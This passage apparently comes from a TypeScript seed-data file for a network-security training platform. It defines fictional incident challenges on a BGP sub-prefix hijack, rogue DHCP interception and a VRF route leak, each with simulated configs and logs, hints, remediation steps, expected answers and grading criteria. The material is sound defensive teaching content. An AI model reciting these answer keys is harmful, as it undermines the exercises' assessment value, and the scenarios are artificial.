import type { ChallengeDifficulty } from './entitlements';
import type { NetworkTopologyData } from './scenarioQuality';
import type { DynamicEvidenceItem } from './store';

export interface DomainSeedBlueprint {
  code: string;
  domain: string;
  environment: string;
  titles: Record<ChallengeDifficulty, string>;
  severityByDifficulty: Record<ChallengeDifficulty, 'Low' | 'Medium' | 'High' | 'Critical'>;
  briefing: string;
  objective: string;
  coreArtifacts: [Omit<DynamicEvidenceItem, 'id'>, Omit<DynamicEvidenceItem, 'id'>];
  extraArtifacts: [
    Omit<DynamicEvidenceItem, 'id'>,
    Omit<DynamicEvidenceItem, 'id'>,
    Omit<DynamicEvidenceItem, 'id'>,
    Omit<DynamicEvidenceItem, 'id'>,
  ];
  topology: NetworkTopologyData;
  hints: [string, string, string];
  expectedAnswer: string;
  evaluationCriteria: [string, string, string];
  incidentSummary: string;
  rootCause: string;
  primaryFinding1: string;
  primaryConclusion1: string;
  primaryFinding2: string;
  primaryConclusion2: string;
  extraFinding3: string;
  extraConclusion3: string;
  containmentSteps: [string, string];
  remediationSteps: [string, string, string];
  recoverySteps: [string];
  verificationSteps: [string, string];
  keyTakeaways: [string, string];
  cybersecurityConcepts: [string, string, string];
}

export const DOMAIN_SEED_BLUEPRINTS_A: readonly DomainSeedBlueprint[] = [
  {
    code: 'BGP',
    domain: 'Routing Security and BGP',
    environment: 'Enterprise Dual-Homed WAN Edge (Cisco IOS-XE / RPKI)',
    titles: {
      Easy: 'Missing Inbound eBGP Prefix Filter Accepting Sub-Prefix Hijack',
      Medium: 'Leaked Transit Announcement Across Dual-Homed eBGP Edge',
      Hard: 'Unvalidated RPKI Invalid Sub-Prefix Redirecting Partner VPN Traffic',
      Expert: 'Multi-Peer BGP Route-Map Fallthrough Accepting Spoofed More-Specific Prefix',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Partner API traffic from WAN router WAN-EDGE-02 (192.0.2.1) destined to partner gateway 198.51.100.20 abruptly shifted away from primary peer AS64510 (203.0.113.1) onto secondary peer AS64520 (203.0.113.9), causing TLS handshake failures.',
    objective:
      'Determine why WAN-EDGE-02 selected AS64520 for traffic to 198.51.100.20 and specify the routing policy controls required to prevent unauthorized sub-prefix acceptance.',
    coreArtifacts: [
      {
        label: 'WAN-EDGE-02 BGP Configuration',
        category: 'Cisco IOS-XE Config',
        formatHint: 'config',
        content: [
          'router bgp 65200',
          ' bgp log-neighbor-changes',
          ' rpki server 10.20.1.50 port 3323 refresh 300',
          ' neighbor 203.0.113.1 remote-as 64510',
          ' neighbor 203.0.113.9 remote-as 64520',
          ' !',
          ' address-family ipv4',
          '  bgp bestpath prefix-validate allow-invalid',
          '  neighbor 203.0.113.1 activate',
          '  neighbor 203.0.113.1 route-map RM-IN-PRIMARY in',
          '  neighbor 203.0.113.9 activate',
          ' exit-address-family',
        ].join('\n'),
      },
      {
        label: 'WAN-EDGE-02 BGP RIB and RPKI Table',
        category: 'Routing Telemetry',
        formatHint: 'config',
        content: [
          'WAN-EDGE-02# show ip bgp 198.51.100.20',
          'BGP routing table entry for 198.51.100.0/25, version 418',
          'Paths: (1 available, best #1, table default) - RPKI State: INVALID',
          '  64520 64599',
          '    203.0.113.9 from 203.0.113.9 (203.0.113.9)',
          '      Origin IGP, localpref 100, valid, external, best',
          'WAN-EDGE-02# show ip bgp 198.51.100.0 255.255.255.0',
          'BGP routing table entry for 198.51.100.0/24, version 302 - RPKI State: VALID (Origin AS64510)',
          '  64510, via 203.0.113.1, localpref 200, valid, external',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'WAN-EDGE-02 Egress NetFlow Summary',
        category: 'Flow Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-11-18T14:12:04Z src=192.0.2.1:52140 dst=198.51.100.20:443 nexthop=203.0.113.9 pkts=18 bytes=1940 flags=SYN,RST',
          '2026-11-18T14:12:09Z src=192.0.2.1:52144 dst=198.51.100.20:443 nexthop=203.0.113.9 pkts=14 bytes=1512 flags=SYN,RST',
          '2026-11-18T14:12:15Z src=192.0.2.1:50112 dst=203.0.113.200:443 nexthop=203.0.113.1 pkts=220 bytes=184200 flags=ACK,PSH',
        ].join('\n'),
      },
      {
        label: 'RPKI Validator Cache Status (10.20.1.50)',
        category: 'Validator Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-11-18T14:10:00Z rpki-validator[1840]: session=192.0.2.1 serial=88412 status=SYNCED',
          '2026-11-18T14:10:00Z rpki-validator[1840]: ROA prefix=198.51.100.0/24 maxLength=24 origin=AS64510 trustAnchor=ARIN',
          '2026-11-18T14:11:55Z rpki-validator[1840]: update prefix=198.51.100.0/25 origin=AS64599 evaluation=INVALID_MAXLEN_AND_ORIGIN',
        ].join('\n'),
      },
      {
        label: 'NOC Scheduled Maintenance Log',
        category: 'Change Management Log',
        formatHint: 'syslog',
        content: [
          '2026-11-18T08:00:00Z CHG-4410: Completed optical transceiver check on WAN-EDGE-02 Gi0/0/0 (203.0.113.1).',
          '2026-11-18T08:15:00Z CHG-4410: Verified BGP session to AS64510 (203.0.113.1) Established with 0 flaps since 08:05:00Z.',
          '2026-11-18T14:13:00Z NOC-NOTE: Optical levels on Gi0/0/0 remain nominal (-4.1 dBm rx); link remained up continuously.',
        ].join('\n'),
      },
      {
        label: 'App Gateway TLS Client Alert Log',
        category: 'Application Log',
        formatHint: 'syslog',
        content: [
          '2026-11-18T14:12:05Z APP-GW-01 tls-client[4102]: peer=198.51.100.20:443 alert="certificate_unknown" presented_cn="transit-sink.invalid" expected_san="api.partner-64510.example"',
          '2026-11-18T14:12:10Z APP-GW-01 tls-client[4102]: peer=198.51.100.20:443 aborting mTLS connection before payload transmission',
          '2026-11-18T14:12:16Z APP-GW-01 healthd[912]: circuit_breaker=OPEN target=198.51.100.20:443',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'WAN-EDGE-02 (AS65200) peering with primary AS64510 and secondary AS64520.',
      nodes: [
        { id: 'wan2', label: 'WAN-EDGE-02', type: 'router', ipOrCidr: '192.0.2.1', zone: 'WAN Edge', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'validator', label: 'RPKI-CACHE-01', type: 'server', ipOrCidr: '10.20.1.50', zone: 'Core Mgmt', evidenceIds: ['ev-1'] },
        { id: 'isp1', label: 'AS64510 Peer', type: 'router', ipOrCidr: '203.0.113.1', zone: 'External WAN', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'isp2', label: 'AS64520 Peer', type: 'router', ipOrCidr: '203.0.113.9', zone: 'External WAN', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'wan2', to: 'validator', label: 'RTR TCP/3323', protocol: 'RPKI-RTR' },
        { from: 'wan2', to: 'isp1', label: 'Primary eBGP', protocol: 'TCP/179' },
        { from: 'wan2', to: 'isp2', label: 'Secondary eBGP', protocol: 'TCP/179' },
      ],
    },
    hints: [
      'Compare how longest-prefix matching interacts with the BGP table entries for 198.51.100.20.',
      'Inspect the IPv4 address-family settings on WAN-EDGE-02 for RPKI invalid prefix handling and inbound filtering on neighbor 203.0.113.9.',
      'Remove bgp bestpath prefix-validate allow-invalid and attach an inbound prefix-list/route-map on 203.0.113.9 rejecting RPKI-invalid and unauthorized more-specific prefixes.',
    ],
    expectedAnswer:
      'WAN-EDGE-02 accepted an unauthorized more-specific /25 prefix (198.51.100.0/25 originated by AS64599 via secondary peer 203.0.113.9 in AS64520) that overrides the legitimate RPKI-valid 198.51.100.0/24 route from AS64510 (203.0.113.1) due to longest-prefix matching. This succeeded because neighbor 203.0.113.9 lacks an inbound route-map/prefix-list and "bgp bestpath prefix-validate allow-invalid" permits RPKI-invalid routes into best-path selection. Remove "bgp bestpath prefix-validate allow-invalid" so RPKI-invalid prefixes are rejected, apply a strict inbound route-map and prefix-list on neighbor 203.0.113.9, and verify forwarding to 198.51.100.20 returns to 203.0.113.1.',
    evaluationCriteria: [
      'Identify that longest-prefix match on RPKI-invalid 198.51.100.0/25 via 203.0.113.9 (AS64520/AS64599) overrode the legitimate 198.51.100.0/24 route via 203.0.113.1 (AS64510).',
      'Pinpoint both configuration flaws on WAN-EDGE-02: "bgp bestpath prefix-validate allow-invalid" and the missing inbound route-map/prefix-list on neighbor 203.0.113.9.',
      'Specify safe remediation removing allow-invalid, enforcing inbound prefix/RPKI filtering on 203.0.113.9, and verifying best-path restoration.',
    ],
    incidentSummary:
      'WAN-EDGE-02 diverted traffic for partner endpoint 198.51.100.20 onto secondary peer 203.0.113.9 (AS64520) after accepting an RPKI-invalid sub-prefix 198.51.100.0/25 originated by AS64599.',
    rootCause:
      'Neighbor 203.0.113.9 on WAN-EDGE-02 was activated without an inbound route-map or prefix-list, and the IPv4 address-family configured "bgp bestpath prefix-validate allow-invalid". When 203.0.113.9 advertised the RPKI-invalid more-specific prefix 198.51.100.0/25, IOS-XE installed it in the RIB and FIB ahead of the RPKI-valid 198.51.100.0/24 route from 203.0.113.1 (localpref 200) because IP forwarding always prefers the longest prefix match.',
    primaryFinding1:
      'Configures "bgp bestpath prefix-validate allow-invalid" under address-family ipv4 and omits any inbound route-map on neighbor 203.0.113.9.',
    primaryConclusion1:
      'Explains why WAN-EDGE-02 accepted an unfiltered, RPKI-invalid sub-prefix from secondary peer AS64520.',
    primaryFinding2:
      'Shows 198.51.100.0/25 learned from 203.0.113.9 (AS64520 64599) marked RPKI INVALID as best path alongside RPKI VALID 198.51.100.0/24 via 203.0.113.1.',
    primaryConclusion2:
      'Proves longest-prefix matching on the /25 sub-prefix overrode the higher-localpref /24 route to 198.51.100.20.',
    extraFinding3:
      'Records outbound TCP/443 flows from 192.0.2.1 to 198.51.100.20 exiting toward next-hop 203.0.113.9 and terminating with RST/TLS certificate failures.',
    extraConclusion3:
      'Confirms active data-plane redirection caused by the hijacked /25 route while mTLS prevented payload leakage.',
    containmentSteps: [
      'Apply an immediate inbound prefix-list or route-map on neighbor 203.0.113.9 denying 198.51.100.0/25 and RPKI-invalid prefixes, then perform a soft inbound BGP refresh.',
      'Confirm application gateway mTLS rejection prevented sensitive payload transmission during the hijack window.',
    ],
    remediationSteps: [
      'Remove "bgp bestpath prefix-validate allow-invalid" under address-family ipv4 on WAN-EDGE-02 so RPKI-invalid routes are excluded from BGP best-path selection.',
      'Attach an explicit inbound route-map on neighbor 203.0.113.9 matching rpki invalid -> deny and enforcing prefix-length bounds and bogon/partner prefix filters.',
      'Standardize inbound eBGP policy templates across all external peers with automated RPKI ROA drop enforcement.',
    ],
    recoverySteps: [
      'Execute "clear ip bgp 203.0.113.9 soft in" and reset the application gateway circuit breaker for 198.51.100.20 once forwarding returns to 203.0.113.1.',
    ],
    verificationSteps: [
      'Run "show ip bgp 198.51.100.20" on WAN-EDGE-02 to confirm 198.51.100.0/25 is rejected and 198.51.100.0/24 via 203.0.113.1 (RPKI VALID) is selected.',
      'Verify TLS handshakes from APP-GW-01 to 198.51.100.20:443 validate the expected partner SAN cleanly.',
    ],
    keyTakeaways: [
      'Longest-prefix matching overrides BGP local-preference, so a /25 sub-prefix hijack always beats a legitimate /24 route unless blocked by RPKI drop policy or inbound prefix filtering.',
      'Deploying an RPKI validator provides no protection if "allow-invalid" remains enabled in BGP best-path selection.',
    ],
    cybersecurityConcepts: ['BGP Sub-Prefix Hijacking', 'RPKI Origin Validation', 'Inbound eBGP Route Filtering'],
  },
  {
    code: 'L2S',
    domain: 'Layer 2 Security, ARP and DHCP',
    environment: 'Campus Access Switching (Cisco Catalyst IOS-XE)',
    titles: {
      Easy: 'Untrusted Uplink Misconfiguration Blocking Legitimate DHCP Offers on Access VLAN',
      Medium: 'Unauthorized DHCP Server Winning Lease Race on Unprotected Access Port',
      Hard: 'Layer 2 Rogue DHCP and DAI Trust Misconfiguration Intercepting User Traffic',
      Expert: 'Cross-Switch DHCP Snooping Trust Drift Enabling Default-Gateway MitM',
    },
    severityByDifficulty: { Easy: 'Medium', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Workstations on VLAN 20 (10.20.20.0/24) connected to access switch ACC-SW-04 (10.20.0.14) began receiving default gateway 10.20.20.250 instead of core SVI gateway 10.20.20.1, routing user traffic through an unauthorized workstation on port Gi1/0/18.',
    objective:
      'Identify the Layer 2 switch misconfigurations on ACC-SW-04 that permitted the unauthorized gateway assignment and ARP interception, and define safe remediation steps.',
    coreArtifacts: [
      {
        label: 'ACC-SW-04 Running Switchport and Snooping Config',
        category: 'Cisco IOS-XE Config',
        formatHint: 'config',
        content: [
          'ip dhcp snooping',
          'ip dhcp snooping vlan 10',
          'ip arp inspection vlan 10',
          '!',
          'interface GigabitEthernet1/0/18',
          ' description Floor2-ConfRoom-Jack18',
          ' switchport mode access',
          ' switchport access vlan 20',
          ' ip dhcp snooping trust',
          '!',
          'interface TenGigabitEthernet1/1/1',
          ' description Uplink-to-CORE-SW-01',
          ' switchport mode trunk',
          ' ip dhcp snooping trust',
          ' ip arp inspection trust',
        ].join('\n'),
      },
      {
        label: 'ACC-SW-04 Syslog and MAC Address Table',
        category: 'Switch Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-11-19T09:22:11Z ACC-SW-04 %LINEPROTO-5-UPDOWN: Interface Gi1/0/18, changed state to up',
          '2026-11-19T09:22:40Z ACC-SW-04 DHCP-TRACE: DHCPOFFER vlan=20 src_mac=0050.56aa.7712 src_ip=10.20.20.250 yiaddr=10.20.20.84 router_opt=10.20.20.250 dns_opt=10.20.20.250 rx_port=Gi1/0/18',
          'ACC-SW-04# show mac address-table interface Gi1/0/18',
          '  20    0050.56aa.7712    DYNAMIC     Gi1/0/18',
          '  20    0050.56aa.9901    DYNAMIC     Gi1/0/18',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'Workstation Lease Snapshot (10.20.20.84)',
        category: 'Endpoint Network State',
        formatHint: 'config',
        content: [
          'IPv4 Address. . . . . . . . . . . : 10.20.20.84(Preferred)',
          'Subnet Mask . . . . . . . . . . . : 255.255.255.0',
          'Default Gateway . . . . . . . . . : 10.20.20.250',
          'DHCP Server . . . . . . . . . . . : 10.20.20.250',
          'DNS Servers . . . . . . . . . . . : 10.20.20.250',
        ].join('\n'),
      },
      {
        label: 'CORE-SW-01 ARP and Relay Log (10.20.20.1)',
        category: 'Core Switch Log',
        formatHint: 'syslog',
        content: [
          '2026-11-19T09:22:40Z CORE-SW-01 %DHCP_RELAY-6-FORWARD: Relayed DHCPDISCOVER from 001e.6711.2208 on Vlan20 to 10.20.0.50',
          '2026-11-19T09:22:41Z CORE-SW-01 %ARP-4-DUPADDR: Gratuitous ARP seen on Vlan20 for 10.20.20.84 via 0050.56aa.7712',
          '2026-11-19T09:23:05Z CORE-SW-01 NAT-FLOW: internal=10.20.20.250 -> dst=198.51.100.44:443 proxied_clients=6',
        ].join('\n'),
      },
      {
        label: 'Enterprise DHCP Server Lease Log (10.20.0.50)',
        category: 'DHCP Server Log',
        formatHint: 'syslog',
        content: [
          '2026-11-19T09:22:40Z dhcpd[2104]: DHCPOFFER on 10.20.20.112 to 001e.6711.2208 via 10.20.20.1 (relay)',
          '2026-11-19T09:22:45Z dhcpd[2104]: Offer 10.20.20.112 expired without DHCPREQUEST from 001e.6711.2208 (client accepted faster local offer)',
          '2026-11-19T09:20:00Z dhcpd[2104]: Scope VLAN10 (10.20.10.0/24) operating normally; 0 unrequested offers.',
        ].join('\n'),
      },
      {
        label: 'IT Facilities Work Order Log',
        category: 'Change Management Log',
        formatHint: 'syslog',
        content: [
          '2026-11-18T17:10:00Z WO-8821: Temporary wireless presentation bridge tested on Gi1/0/18; technician requested temporary port trust during lab test and forgot rollback.',
          '2026-11-19T08:30:00Z WO-8830: Routine UPS battery self-test in Closet 2B completed with zero switch reboots.',
          '2026-11-19T09:15:00Z WO-8832: Conference room wall jack Gi1/0/18 left active and accessible without 802.1X or port-security.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Campus access switch ACC-SW-04 serving VLAN 20 endpoints and trunking to CORE-SW-01.',
      nodes: [
        { id: 'core1', label: 'CORE-SW-01', type: 'switch', ipOrCidr: '10.20.20.1', zone: 'Campus Core', evidenceIds: ['ev-1'] },
        { id: 'dhcp1', label: 'CORP-DHCP-01', type: 'server', ipOrCidr: '10.20.0.50', zone: 'Core Services', evidenceIds: ['ev-1'] },
        { id: 'acc4', label: 'ACC-SW-04', type: 'switch', ipOrCidr: '10.20.0.14', zone: 'Floor 2 Access', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'port18', label: 'Gi1/0/18 Host', type: 'endpoint', ipOrCidr: '10.20.20.250', zone: 'VLAN 20', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'core1', to: 'dhcp1', label: 'DHCP Relay', protocol: 'UDP/67' },
        { from: 'core1', to: 'acc4', label: 'Te1/1/1 Trunk', protocol: '802.1Q' },
        { from: 'acc4', to: 'port18', label: 'Access VLAN 20', protocol: 'Ethernet' },
      ],
    },
    hints: [
      'Check which VLANs actually have DHCP snooping and Dynamic ARP Inspection enabled globally on ACC-SW-04.',
      'Examine the interface configuration on Gi1/0/18 and correlate it with the DHCPOFFER trace on VLAN 20.',
      'Remove ip dhcp snooping trust from Gi1/0/18, enable ip dhcp snooping vlan 10,20 and ip arp inspection vlan 10,20, and enforce port-security/IP Source Guard on access ports.',
    ],
    expectedAnswer:
      'ACC-SW-04 only enabled DHCP snooping and Dynamic ARP Inspection (DAI) on VLAN 10 ("ip dhcp snooping vlan 10" and "ip arp inspection vlan 10"), leaving VLAN 20 unprotected, and conference-room access port Gi1/0/18 was erroneously configured with "ip dhcp snooping trust" and no port-security. This allowed device 0050.56aa.7712 (10.20.20.250) on Gi1/0/18 to win DHCP lease races with rogue DHCPOFFER packets setting itself as default gateway and DNS server. Shut down or isolate Gi1/0/18, remove "ip dhcp snooping trust" from Gi1/0/18 (keeping trust only on uplink Te1/1/1), enable "ip dhcp snooping vlan 10,20" and "ip arp inspection vlan 10,20" (plus IP Source Guard and port-security), and renew affected VLAN 20 client leases.',
    evaluationCriteria: [
      'Identify both configuration gaps on ACC-SW-04: VLAN 20 omitted from global DHCP snooping/DAI and access port Gi1/0/18 configured with "ip dhcp snooping trust".',
      'Correlate switch telemetry showing MAC 0050.56aa.7712 on Gi1/0/18 issuing rogue DHCPOFFERs (gateway/DNS 10.20.20.250) to VLAN 20 clients.',
      'Provide safe remediation isolating Gi1/0/18, revoking port trust, enabling DHCP snooping and DAI across VLAN 20 while keeping Te1/1/1 trusted, and renewing client leases.',
    ],
    incidentSummary:
      'An unauthorized host (10.20.20.250, MAC 0050.56aa.7712) plugged into conference-room port Gi1/0/18 on ACC-SW-04 served rogue DHCP leases on VLAN 20, intercepting client traffic as a man-in-the-middle gateway.',
    rootCause:
      'ACC-SW-04 omitted VLAN 20 from both "ip dhcp snooping vlan 10" and "ip arp inspection vlan 10", and access interface Gi1/0/18 had "ip dhcp snooping trust" left enabled without port-security or 802.1X. Consequently, local DHCPOFFER frames from 10.20.20.250 on Gi1/0/18 bypassed filtering and beat relayed offers from CORP-DHCP-01 (10.20.0.50).',
    primaryFinding1:
      'Enables DHCP snooping and DAI only on VLAN 10 while configuring "ip dhcp snooping trust" on user access interface Gi1/0/18.',
    primaryConclusion1:
      'Demonstrates why server-direction DHCP messages and spoofed ARP replies on VLAN 20 were permitted on an endpoint wall jack.',
    primaryFinding2:
      'Logs a DHCPOFFER arriving on Gi1/0/18 from 0050.56aa.7712 (10.20.20.250) advertising itself as default router and DNS server alongside multiple MAC addresses on Gi1/0/18.',
    primaryConclusion2:
      'Confirms the active rogue DHCP server location and Layer 2 traffic interception on port Gi1/0/18.',
    extraFinding3:
      'Shows client 10.20.20.84 configured with gateway and DNS 10.20.20.250 while CORE-SW-01 observes 10.20.20.250 NAT-proxying multiple client flows.',
    extraConclusion3:
      'Verifies active man-in-the-middle interception of VLAN 20 workstation traffic.',
    containmentSteps: [
      'Administratively shut down interface Gi1/0/18 on ACC-SW-04 and clear the rogue MAC/ARP entries on ACC-SW-04 and CORE-SW-01.',
      'Force DHCP lease release/renewal on affected VLAN 20 endpoints so workstations reacquire gateway 10.20.20.1.',
    ],
    remediationSteps: [
      'Remove "ip dhcp snooping trust" from Gi1/0/18 so only legitimate upstream trunk Te1/1/1 remains trusted for DHCP snooping and DAI.',
      'Enable "ip dhcp snooping vlan 10,20" and "ip arp inspection vlan 10,20" globally on ACC-SW-04, and apply DHCP/ARP rate-limiting plus "ip verify source" on untrusted access ports.',
      'Enforce port-security or 802.1X NAC on conference-room and public wall jacks.',
    ],
    recoverySteps: [
      'Verify DHCP snooping binding table population for VLAN 20 clients and confirm workstations resolve DNS via enterprise resolvers.',
    ],
    verificationSteps: [
      'Run "show ip dhcp snooping" and "show ip arp inspection vlan 20" on ACC-SW-04 to confirm VLAN 20 is active and only Te1/1/1 is listed as trusted.',
      'Confirm VLAN 20 workstations receive default gateway 10.20.20.1 from 10.20.0.50 and that simulated DHCPOFFER frames on access ports are dropped.',
    ],
    keyTakeaways: [
      'Global DHCP snooping and Dynamic ARP Inspection do not protect a VLAN unless that VLAN ID is explicitly included in the snooping and DAI VLAN lists.',
      'DHCP snooping trust must never be left on endpoint or conference-room access ports; restrict trust strictly to verified distribution uplinks.',
    ],
    cybersecurityConcepts: ['DHCP Snooping Enforcement', 'Dynamic ARP Inspection (DAI)', 'Access Port Trust Hardening'],
  },
  {
    code: 'VRF',
    domain: 'VLAN and VRF Segmentation',
    environment: 'Data Center Distribution Switch / MPLS-Lite VRF Core (Cisco NX-OS)',
    titles: {
      Easy: 'Native VLAN Mismatch Bridging Guest Wi-Fi Traffic into Corporate Subnet',
      Medium: 'Overlapping VRF Route-Target Import Leaking PCI Segment into Shared Services',
      Hard: 'Unfiltered Inter-VRF Route Leak Exposing Cardholder VLAN to Guest VRF',
      Expert: 'Bidirectional VRF Route-Target Drift and Trunk Native-VLAN Hopping Exposure',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Security monitoring detected that a kiosk host (10.90.10.45) in VRF GUEST_WIFI on aggregation switch DC-AGG-01 (10.10.0.2) successfully established TCP/1433 connections to cardholder database server 10.50.30.20 in VRF PCI_CDE without traversing inspection firewall FW-INTERNAL-01 (10.10.254.1).',
    objective:
      'Determine how traffic bypassed FW-INTERNAL-01 between VRF GUEST_WIFI and VRF PCI_CDE on DC-AGG-01 and prescribe the exact VRF segmentation fixes.',
    coreArtifacts: [
      {
        label: 'DC-AGG-01 VRF and BGP EVPN/VPNv4 Definition',
        category: 'Cisco NX-OS Config',
        formatHint: 'config',
        content: [
          'vrf context PCI_CDE',
          '  rd 65100:50',
          '  address-family ipv4 unicast',
          '    route-target export 65100:50',
          '    route-target import 65100:50',
          '    route-target import 65100:90',
          '!',
          'vrf context GUEST_WIFI',
          '  rd 65100:90',
          '  address-family ipv4 unicast',
          '    route-target export 65100:90',
          '    route-target import 65100:90',
          '    route-target import 65100:50',
        ].join('\n'),
      },
      {
        label: 'DC-AGG-01 VRF Routing Tables and Flow Log',
        category: 'Switch Routing Telemetry',
        formatHint: 'config',
        content: [
          'DC-AGG-01# show ip route vrf GUEST_WIFI 10.50.30.20',
          '10.50.30.0/24, ubest/mbest: 1/0, attached, leaked from vrf PCI_CDE',
          '    *via 10.50.30.1%PCI_CDE, Vlan50, [20/0], bgp-65100',
          'DC-AGG-01# show logging last 3',
          '2026-11-20T11:04:19Z DC-AGG-01 %ACLLOG-5-FLOW: vrf=GUEST_WIFI src=10.90.10.45:54022 dst=10.50.30.20:1433 proto=TCP action=ROUTED_LOCAL',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'FW-INTERNAL-01 Session Lookup (10.10.254.1)',
        category: 'Firewall Log',
        formatHint: 'syslog',
        content: [
          'FW-INTERNAL-01> show session all filter source 10.90.10.45 destination 10.50.30.20',
          'No active or historical sessions matching 10.90.10.45 -> 10.50.30.20.',
          '2026-11-20T11:04:00Z FW-INTERNAL-01 policy-audit: Zone GUEST_WIFI -> Zone PCI_CDE action=DENY_ALL hit_count=0',
        ].join('\n'),
      },
      {
        label: 'DC-AGG-01 Configuration Accounting Log',
        category: 'AAA Accounting Log',
        formatHint: 'syslog',
        content: [
          '2026-11-20T10:48:12Z DC-AGG-01 %AAA-6-CMD: user=netops_jdoe cmd="vrf context PCI_CDE ; address-family ipv4 unicast ; route-target import 65100:90" (ticket=CHG-5102-DNS-SHARE-TYPO)',
          '2026-11-20T10:48:31Z DC-AGG-01 %AAA-6-CMD: user=netops_jdoe cmd="vrf context GUEST_WIFI ; address-family ipv4 unicast ; route-target import 65100:50"',
          '2026-11-20T10:49:00Z DC-AGG-01 %VSHD-5-CFG_COMMIT: Shared-services RT is 65100:100, not 65100:50/90',
        ].join('\n'),
      },
      {
        label: 'PCI Database Server Netstat (10.50.30.20)',
        category: 'Host Telemetry',
        formatHint: 'syslog',
        content: [
          'Proto  Local Address          Foreign Address        State       PID/Program',
          'tcp    10.50.30.20:1433       10.90.10.45:54022      ESTABLISHED 3120/sqlservr',
          '2026-11-20T11:04:20Z mssql-audit[3120]: login_failed user="sa" client=10.90.10.45 reason="Account disabled by CIS policy"',
        ].join('\n'),
      },
      {
        label: 'Core Trunk Allowed-VLAN Audit',
        category: 'Switch Interface Audit',
        formatHint: 'config',
        content: [
          'interface port-channel10',
          '  description Uplink-to-FW-INTERNAL-01',
          '  switchport mode trunk',
          '  switchport trunk native vlan 999',
          '  switchport trunk allowed vlan 50,90,100',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'DC-AGG-01 hosting VRF GUEST_WIFI (VLAN 90, 10.90.10.0/24) and VRF PCI_CDE (VLAN 50, 10.50.30.0/24) below FW-INTERNAL-01.',
      nodes: [
        { id: 'agg1', label: 'DC-AGG-01', type: 'switch', ipOrCidr: '10.10.0.2', zone: 'DC Aggregation', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'fw1', label: 'FW-INTERNAL-01', type: 'firewall', ipOrCidr: '10.10.254.1', zone: 'Segmentation Edge', evidenceIds: ['ev-1'] },
        { id: 'guest', label: 'Kiosk 10.90.10.45', type: 'endpoint', ipOrCidr: '10.90.10.45', zone: 'VRF GUEST_WIFI (10.90.10.0/24)', evidenceIds: ['ev-2'] },
        { id: 'pci', label: 'PCI-DB-01', type: 'server', ipOrCidr: '10.50.30.20', zone: 'VRF PCI_CDE (10.50.30.0/24)', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'guest', to: 'agg1', label: 'VLAN 90 SVI', protocol: 'IPv4' },
        { from: 'pci', to: 'agg1', label: 'VLAN 50 SVI', protocol: 'IPv4' },
        { from: 'agg1', to: 'fw1', label: 'Po10 VRF Transit', protocol: '802.1Q' },
      ],
    },
    hints: [
      'Examine why FW-INTERNAL-01 never saw the TCP/1433 packets between 10.90.10.45 and 10.50.30.20.',
      'Compare the exported and imported route-target values under vrf context PCI_CDE and vrf context GUEST_WIFI on DC-AGG-01.',
      'Remove route-target import 65100:90 from PCI_CDE and route-target import 65100:50 from GUEST_WIFI so inter-zone routing must traverse FW-INTERNAL-01.',
    ],
    expectedAnswer:
      'DC-AGG-01 was misconfigured with mutual VRF route-target imports: VRF PCI_CDE imports route-target 65100:90 (exported by GUEST_WIFI) and VRF GUEST_WIFI imports route-target 65100:50 (exported by PCI_CDE). This leaked connected subnet 10.50.30.0/24 directly into the GUEST_WIFI routing table and 10.90.10.0/24 into PCI_CDE, allowing DC-AGG-01 to route packets locally in hardware between 10.90.10.45 and 10.50.30.20 and completely bypass FW-INTERNAL-01 (10.10.254.1). Remove "route-target import 65100:90" from VRF PCI_CDE and "route-target import 65100:50" from VRF GUEST_WIFI, terminate active TCP/1433 sessions, enforce VRF route-map import filters if shared-services (65100:100) access is needed, and verify all cross-VRF traffic hits FW-INTERNAL-01.',
    evaluationCriteria: [
      'Identify the mutual VRF route-target leak on DC-AGG-01 (PCI_CDE importing 65100:90 and GUEST_WIFI importing 65100:50).',
      'Explain how direct VRF route leaking caused local L3 switching on DC-AGG-01 between 10.90.10.45 and 10.50.30.20, bypassing FW-INTERNAL-01.',
      'Specify safe removal of the cross-imported route-targets and verification that GUEST_WIFI no longer holds routes to 10.50.30.0/24.',
    ],
    incidentSummary:
      'Mutual route-target cross-imports between VRF GUEST_WIFI (65100:90) and VRF PCI_CDE (65100:50) on DC-AGG-01 leaked cardholder routes directly into the guest VRF, allowing 10.90.10.45 to reach 10.50.30.20:1433 locally without firewall inspection.',
    rootCause:
      'During a change intended for shared services, VRF PCI_CDE was configured with "route-target import 65100:90" and VRF GUEST_WIFI was configured with "route-target import 65100:50" on DC-AGG-01. Because both VRFs imported each other’s exported route-targets directly on the L3 switch, MP-BGP installed direct cross-VRF routes and bypassed FW-INTERNAL-01.',
    primaryFinding1:
      'Configures VRF PCI_CDE to import 65100:90 and VRF GUEST_WIFI to import 65100:50 on DC-AGG-01.',
    primaryConclusion1:
      'Reveals the bidirectional VRF route leak bridging the guest and cardholder routing tables.',
    primaryFinding2:
      'Shows 10.50.30.0/24 installed inside VRF GUEST_WIFI via Vlan50%PCI_CDE and logs local routing of 10.90.10.45 -> 10.50.30.20:1433.',
    primaryConclusion2:
      'Proves packets were switched directly across VRFs on DC-AGG-01 rather than sent to FW-INTERNAL-01.',
    extraFinding3:
      'Confirms zero matching sessions on FW-INTERNAL-01 while AAA logs show operator typo importing 65100:50/90 instead of shared-services 65100:100.',
    extraConclusion3:
      'Corroborates the firewall bypass and pinpoints the exact configuration change that introduced the leak.',
    containmentSteps: [
